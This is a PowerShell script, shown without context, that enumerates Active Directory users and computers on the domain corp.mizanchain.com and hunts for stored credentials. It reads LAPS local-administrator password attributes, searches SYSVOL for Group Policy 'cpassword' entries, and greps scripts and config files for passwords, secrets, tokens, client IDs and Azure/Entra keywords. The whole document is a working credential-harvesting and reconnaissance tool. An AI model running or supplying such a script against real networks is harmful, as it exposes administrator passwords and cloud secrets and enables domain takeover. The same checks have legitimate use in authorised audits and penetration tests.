$ErrorActionPreference='Continue'
function DumpS($r,$props,$tag){
  foreach($p in $props){[void]$r.PropertiesToLoad.Add($p)}
  $r.PageSize=500
  $res=$r.FindAll()
  "$tag count " + $res.Count
  foreach($u in $res){
    $v=@()
    foreach($p in $props){ $x=$u.Properties[$p]; if($x -and $x.Count -gt 0){ $v += ($p+'='+($x -join '|')) } }
    if($v.Count -gt 0){ $v -join ' ; ' }
  }
}
"=== USERS_ATTRS"
$r=New-Object System.DirectoryServices.DirectorySearcher
$r.Filter='(&(objectCategory=person)(objectClass=user))'
DumpS $r @('sAMAccountName','userPrincipalName','description','info','scriptPath','comment','url','wWWHomePage','mail','ms-Mcs-AdmPwd') 'users'
"=== COMPUTERS_ATTRS"
$r=New-Object System.DirectoryServices.DirectorySearcher
$r.Filter='(&(objectCategory=computer)(objectClass=computer))'
DumpS $r @('sAMAccountName','dNSHostName','description','info','location','comment','ms-Mcs-AdmPwd','msLAPS-Password') 'computers'
"=== KWSEARCH"
$r=New-Object System.DirectoryServices.DirectorySearcher
$r.Filter='(|(description=*zure*)(description=*ntra*)(description=*loud*)(description=*SSO*)(info=*zure*)(info=*ntra*)(info=*loud*)(comment=*zure*)(comment=*ntra*)(comment=*loud*)(url=*azure*)(wWWHomePage=*azure*))'
DumpS $r @('sAMAccountName','objectClass','description','info','comment','url','wWWHomePage') 'kw'
"=== LAPS_SCHEMA"
$r=New-Object System.DirectoryServices.DirectorySearcher
$r.Filter='(objectClass=computer)'
DumpS $r @('sAMAccountName','ms-Mcs-AdmPwd','msLAPS-Password') 'laps'
"=== GPP"
$files = Get-ChildItem 'C:\Windows\SYSVOL\sysvol' -Recurse -File -Include *.xml -ErrorAction SilentlyContinue
"xmlcount " + $files.Count
foreach($f in $files){ $m=Select-String -Path $f.FullName -Pattern 'cpassword' -SimpleMatch -ErrorAction SilentlyContinue; if($m){ "FILE "+$f.FullName; ($m.Line -replace '\s+',' ' | Select-Object -First 4) } }
"=== SCRIPTS"
Get-ChildItem 'C:\Windows\SYSVOL\sysvol\corp.mizanchain.com\scripts' -Recurse -File -ErrorAction SilentlyContinue | Select-Object -First 120 FullName,Length | Format-Table -Auto | Out-String -Width 200
"=== KEYWORDS"
$fs = Get-ChildItem 'C:\Windows\SYSVOL\sysvol' -Recurse -File -Include *.xml,*.ps1,*.bat,*.cmd,*.txt,*.ini,*.config,*.vbs,*.json,*.csv -ErrorAction SilentlyContinue
"filecount " + $fs.Count
$n=0
foreach($f in $fs){ $m=Select-String -Path $f.FullName -Pattern 'passw|secret|azure|entra|cloudadmin|client_id|cpassword|TOKEN|sas=' -ErrorAction SilentlyContinue; if($m){ $n++; "FILE "+$f.FullName; ($m.Line -replace '\s+',' ' | Select-Object -First 5) }; if($n -ge 60){break} }
"=== DIRS"
Get-ChildItem 'C:\Windows\SYSVOL\sysvol\corp.mizanchain.com' -Directory -ErrorAction SilentlyContinue | Select-Object FullName